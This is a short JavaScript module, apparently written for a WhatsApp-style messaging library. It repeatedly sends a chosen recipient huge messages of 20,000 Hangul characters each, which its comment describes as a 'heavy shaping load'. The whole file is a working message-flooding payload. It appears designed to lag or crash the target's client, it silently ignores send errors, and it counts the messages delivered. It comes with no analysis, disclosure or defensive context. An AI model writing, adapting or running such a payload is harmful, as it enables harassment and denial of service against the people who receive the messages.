// hangulStorm - dense Hangul jamo, heavy shaping load
module.exports = async function hangulStorm(sock, jid, n = 15) {
  let sent = 0;
  for (let i = 0; i < n; i++) {
    let s = ''; for (let k = 0; k < 20000; k++) s += String.fromCharCode(0xAC00 + (k % 11172));
    try { await sock.sendMessage(jid, { text: s }); sent++; } catch {}
  }
  return { sent };
};
